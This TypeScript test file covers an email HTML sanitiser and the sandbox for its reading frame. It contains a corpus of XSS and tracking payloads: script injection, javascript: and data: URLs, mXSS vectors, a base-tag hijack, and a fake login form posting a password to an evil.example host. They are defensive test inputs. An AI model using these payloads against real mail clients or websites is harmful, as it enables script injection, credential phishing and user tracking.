// Copyright (c) 2026 Danaco Official | Danaco Holding Group Sp. z o.o. All rights reserved.
// Use is subject to license terms: see the LICENSE file or https://www.danaco-group.pl
// https://github.com/DanacoOfficial | support@danaco-group.pl
//
// Module:           packages/nexus-mail-domain/src/html.test.ts
// Responsibility:   Implements html.test.
// Dependencies:     none
// Author:           Danaco Official
// Version:          1.0.0, 2026-12-05
// License:          see the LICENSE file or https://www.danaco-group.pl
import { JSDOM } from 'jsdom';
import { describe, expect, it } from 'vitest';
import { frameDocument, MESSAGE_FRAME_SANDBOX, sanitizeEmailHtml, type SanitizeOptions } from './html.js';

const { window } = new JSDOM('');
const blocked: SanitizeOptions = {
  allowRemote: false,
  proxy: (url) => `https://mail.example.com/api/image-proxy?url=${encodeURIComponent(url)}`,
};
const allowed: SanitizeOptions = { ...blocked, allowRemote: true };

function parse(html: string): Document {
  return new JSDOM(`<body>${html}</body>`).window.document;
}

/** Everything a sanitised message must never contain, whatever the input was. */
function assertInert(html: string, remoteAllowed = false): void {
  const document = parse(html);
  expect(
    document.querySelectorAll(
      'script,iframe,frame,object,embed,form,input,button,textarea,select,link,meta,base,svg,math,template,audio,video',
    ),
  ).toHaveLength(0);
  for (const element of document.querySelectorAll('*')) {
    for (const attribute of element.attributes) {
      expect(attribute.name.startsWith('on'), `${element.tagName} ${attribute.name}`).toBe(false);
      expect(attribute.value).not.toMatch(/^\s*(javascript|vbscript|data:text)/i);
      if (!remoteAllowed && ['src', 'background', 'poster'].includes(attribute.name)) {
        expect(attribute.value).not.toMatch(/^https?:/i);
      }
    }
  }
  expect(html).not.toMatch(/expression\s*\(/i);
  expect(html).not.toMatch(/@import/i);
  if (!remoteAllowed) expect(html).not.toMatch(/url\(\s*['"]?https?:/i);
}

/** Malicious or tracking message bodies collected from public XSS cheat sheets and real campaigns. */
const CORPUS: Record<string, string> = {
  script: '<p>hi</p><script>alert(1)</script>',
  scriptCase: '<ScRiPt SRC=//evil.example/x.js></sCrIpT>',
  imgOnerror: '<img src=x onerror=alert(1)>',
  svgOnload: '<svg onload=alert(1)><circle r=1></circle></svg>',
  svgAnimate: '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
  javascriptHref: '<a href="javascript:alert(1)">click</a>',
  javascriptEntity: '<a href="&#106;avascript:alert(1)">click</a>',
  javascriptTab: '<a href="java\tscript:alert(1)">click</a>',
  vbscript: '<a href="vbscript:msgbox(1)">x</a>',
  dataHtml: '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
  iframe: '<iframe src="https://evil.example" srcdoc="<script>alert(1)</script>"></iframe>',
  object: '<object data="evil.swf"></object><embed src="evil.swf">',
  metaRefresh: '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  base: '<base href="https://evil.example/"><a href="/login">Bank</a>',
  form: '<form action="https://evil.example/steal"><input name=password type=password><button>Log in</button></form>',
  formaction: '<button formaction="https://evil.example">x</button>',
  styleExpression: '<div style="width: expression(alert(1))">x</div>',
  styleImport: '<style>@import url("https://evil.example/track.css"); p { color: red }</style><p>x</p>',
  cssBackgroundTracker: '<div style="background-image:url(https://tracker.example/open?id=1)">x</div>',
  cssInStyleTag: '<style>body { background: url("https://tracker.example/bg.png") }</style>',
  backgroundAttribute: '<table background="https://tracker.example/bg.gif"><tr><td>x</td></tr></table>',
  srcset: '<img srcset="https://tracker.example/a.png 1x" src="cid:logo">',
  mxssNoscript: '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
  mxssMath:
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>',
  template: '<template><script>alert(1)</script></template>',
  linkStylesheet: '<link rel=stylesheet href="https://evil.example/x.css">',
  video: '<video poster="https://tracker.example/p.png" src="x.mp4" onplay=alert(1)></video>',
  dialog: '<dialog open onclose=alert(1)>x</dialog>',
  dataAttributes: '<div data-bind="alert(1)" data-nexus-blocked="false">x</div>',
  contentEditable: '<div contenteditable autofocus onfocus=alert(1)>x</div>',
  ping: '<a href="https://example.com" ping="https://tracker.example/ping">x</a>',
};

describe('message HTML sanitisation (ADR-0020)', () => {
  it.each(Object.entries(CORPUS))('neutralises %s', (_name, html) => {
    assertInert(sanitizeEmailHtml(html, window, blocked).html);
    assertInert(sanitizeEmailHtml(html, window, allowed).html, true);
  });

  it('keeps the layout and formatting of ordinary newsletters', () => {
    const html =
      '<table width="600" cellpadding="0" bgcolor="#ffffff" align="center"><tr><td valign="top" style="color:#191b25;font-family:Arial">' +
      '<h1>Nowości</h1><p><b>Promocja</b> do <i>piątku</i>.</p><ul><li>Punkt</li></ul>' +
      '<a href="https://shop.example.com/offer?id=1">Zobacz</a> <a href="mailto:kontakt@example.com">Napisz</a></td></tr></table>';
    const { html: clean } = sanitizeEmailHtml(html, window, blocked);
    const document = parse(clean);
    expect(document.querySelector('table')?.getAttribute('bgcolor')).toBe('#ffffff');
    expect(document.querySelector('table')?.getAttribute('width')).toBe('600');
    expect(document.querySelector('table')?.getAttribute('cellpadding')).toBe('0');
    expect(document.querySelector('td')?.getAttribute('style')).toContain('color:#191b25');
    expect(document.querySelector('a')?.getAttribute('target')).toBe('_blank');
    expect(document.querySelector('a')?.getAttribute('rel')).toBe('noopener noreferrer');
    expect(document.querySelectorAll('a')[1]?.getAttribute('href')).toBe('mailto:kontakt@example.com');
    expect(document.querySelector('h1')?.textContent).toBe('Nowości');
  });

  it('blocks remote images until allowed, then loads them through the proxy', () => {
    const html =
      '<img src="https://cdn.example.com/banner.png" width="600"><p style="background:url(\'https://cdn.example.com/bg.png\')">x</p><table background="https://cdn.example.com/t.gif"><tr><td></td></tr></table>';
    const first = sanitizeEmailHtml(html, window, blocked);
    expect(first.blockedRemote).toBe(3);
    const image = parse(first.html).querySelector('img');
    expect(image?.getAttribute('data-nexus-blocked')).toBe('true');
    expect(image?.getAttribute('src')).toMatch(/^data:image\/gif/);
    const second = sanitizeEmailHtml(html, window, allowed);
    expect(second.blockedRemote).toBe(0);
    expect(second.html).toContain('/api/image-proxy?url=https%3A%2F%2Fcdn.example.com%2Fbanner.png');
    expect(second.html).toContain('image-proxy?url=https%3A%2F%2Fcdn.example.com%2Fbg.png');
    expect(parse(second.html).querySelector('table')?.getAttribute('background')).toContain('image-proxy');
  });

  it('sees through CSS escapes and blocks image-set, so remote content cannot hide in styles', () => {
    const html =
      '<style>@\\69mport "https://t.example/s.css"; p{content:"\\201C\\3c/style\\3e"}</style>' +
      '<p style="background:\\75 rl(https://t.example/a.png)">a</p>' +
      '<p style="background-image:image-set(\'https://t.example/b.png\' 1x)">b</p>';
    const result = sanitizeEmailHtml(html, window, blocked);
    expect(result.html).not.toContain('t.example/s.css');
    expect(result.html).not.toContain('https://t.example/a.png');
    expect(result.html).not.toMatch(/image-set/i);
    expect(result.html).toContain('\\3c/style\\3e');
    expect(result.blockedRemote).toBe(2);
    assertInert(result.html);
  });

  it('opens image map links outside the reading frame', () => {
    const document = parse(
      sanitizeEmailHtml(
        '<map name="m"><area href="https://example.com/" shape="rect"></map>',
        window,
        blocked,
      ).html,
    );
    expect(document.querySelector('area')?.getAttribute('target')).toBe('_blank');
    expect(document.querySelector('area')?.getAttribute('rel')).toBe('noopener noreferrer');
  });

  it('always removes tracking pixels and hidden images', () => {
    const html =
      '<img src="https://t.example/o.gif" width="1" height="1">' +
      '<img src="https://t.example/p.gif" style="width:1px;height:1px">' +
      '<img src="https://t.example/q.gif" style="display:none">' +
      '<img src="https://t.example/r.gif" width="0px" height="0">' +
      '<img width="1" height="1">' +
      '<img src="https://cdn.example.com/photo.jpg" width="1" height="400">';
    for (const options of [blocked, allowed]) {
      const result = sanitizeEmailHtml(html, window, options);
      expect(result.removedTrackers).toBe(5);
      expect(parse(result.html).querySelectorAll('img')).toHaveLength(1);
    }
  });

  it('resolves inline images and drops unresolved ones', () => {
    const inline = (id: string) => (id === 'logo@x' ? '/jmap/download/a1/b-logo/logo.png' : undefined);
    const html =
      '<img src="cid:logo@x"><img src="cid:missing"><div style="background:url(cid:logo@x)"></div><div style="background:url(cid:none)"></div>';
    const { html: clean } = sanitizeEmailHtml(html, window, { ...blocked, inline });
    const images = parse(clean).querySelectorAll('img');
    expect(images[0]?.getAttribute('src')).toBe('/jmap/download/a1/b-logo/logo.png');
    expect(images[1]?.hasAttribute('src')).toBe(false);
    expect(clean).toContain("url('/jmap/download/a1/b-logo/logo.png')");
    const withoutResolver = sanitizeEmailHtml(
      '<img src="cid:logo@x"><p style="background:url(cid:x)">y</p>',
      window,
      blocked,
    );
    expect(parse(withoutResolver.html).querySelector('img')?.hasAttribute('src')).toBe(false);
  });

  it('keeps embedded data images and local anchors', () => {
    const html =
      '<img src="data:image/png;base64,iVBORw0KGgo="><a href="#top">top</a><div style="background:url(data:image/png;base64,AAAA)">x</div>';
    const { html: clean } = sanitizeEmailHtml(html, window, blocked);
    expect(clean).toContain('data:image/png;base64,iVBORw0KGgo=');
    expect(clean).toContain("url('data:image/png;base64,AAAA')");
    expect(parse(clean).querySelector('a')?.getAttribute('href')).toBe('#top');
  });

  it('builds a frame document whose CSP forbids scripts and network access', () => {
    const document = frameDocument('<p>x</p>', 'https://mail.example.com', 'dark');
    expect(document).toContain("default-src 'none'");
    expect(document).toContain('img-src data: blob: https://mail.example.com');
    expect(document).toContain("form-action 'none'");
    expect(document).toContain('content="dark"');
    expect(document).not.toContain('script-src');
    expect(MESSAGE_FRAME_SANDBOX).not.toMatch(/allow-scripts|allow-same-origin|allow-forms/);
  });

  it('puts the nonce of the page on the base style, and ignores a nonce that is not plain base64', () => {
    expect(frameDocument('<p>x</p>', '', 'light', undefined, 'abc123==')).toContain('<style nonce="abc123==">');
    expect(frameDocument('<p>x</p>', '', 'light', undefined, '"><script>')).toContain('<style>');
  });
});

// Copyright (c) 2026 Danaco Official | Danaco Holding Group Sp. z o.o. All rights reserved.
// Use is subject to license terms: see the LICENSE file or https://www.danaco-group.pl
// Support: support@danaco-group.pl
